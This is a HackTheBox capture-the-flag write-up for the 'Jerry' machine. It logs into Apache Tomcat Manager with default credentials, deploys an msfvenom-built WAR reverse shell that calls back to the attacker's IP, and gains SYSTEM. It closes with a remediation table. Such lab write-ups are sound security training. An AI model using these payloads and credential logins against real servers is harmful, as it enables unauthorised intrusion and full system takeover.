# Jerry — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.152.234 | **Attacker IP:** 10.10.15.130

## Machine info

![Jerry machine card](images/01-machine-card.png)

## Summary

**Jerry** is a HackTheBox machine built around an Apache Tomcat Manager application left exposed with default administrative credentials, allowing a malicious WAR file to be deployed for direct code execution as SYSTEM.

**Attack chain:** Tomcat Manager Default Credentials → WAR Upload Remote Code Execution → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.152.234

PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache Tomcat/Coyote JSP engine 1.1
|_http-server-header: Apache-Coyote/1.1
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/7.0.88
```

The scan found Apache Tomcat 7.0.88 running on port 8080, a version whose Manager application is commonly left exposed with default credentials.

Browsing to port 8080 confirmed the default Tomcat landing page.

![Tomcat default page](images/02-tomcat-default-page.png)

## 2. Remote Code Execution via WAR Upload

Default credentials `tomcat:s3cret` were tried against the `Tomcat Manager` application, granting access to the web interface.

![Tomcat Manager sign-in](images/03-manager-login.png)

A malicious WAR payload was generated with `msfvenom`:

```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.15.130 LPORT=4444 -f war -o virus.war

Payload size: 1105 bytes
Final size of war file: 1105 bytes
Saved as: virus.war
```

The WAR file was deployed through the `Manager` application, appearing as a new `/virus` context in the list of deployed applications.

![Virus application deployed](images/04-virus-deployed.png)

A `multi/handler` listener was configured to catch the resulting shell:

```
msf > use multi/handler
msf exploit(multi/handler) > set payload java/jsp_shell_reverse_tcp
msf exploit(multi/handler) > set lhost 10.10.15.130
```

Accessing the deployed application triggered the payload. The listener caught the resulting shell:

![Command shell session opened via WAR upload](images/05-reverse-shell.png)

SYSTEM privileges were confirmed directly:

```
C:\apache-tomcat-7.0.88>whoami
nt authority\system
```

Both target files were present in a single file on the desktop of `Administrator`:

![User and Root target files](images/06-user-root-flags.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| `Tomcat Manager` was exposed with the default credential pair `tomcat:s3cret`, allowing arbitrary WAR deployment | Remove default accounts and enforce strong, unique credentials for the `Manager` application |
| The deployed WAR executed with `nt authority\system` privileges | Run the Tomcat service under a low-privilege account instead of SYSTEM |
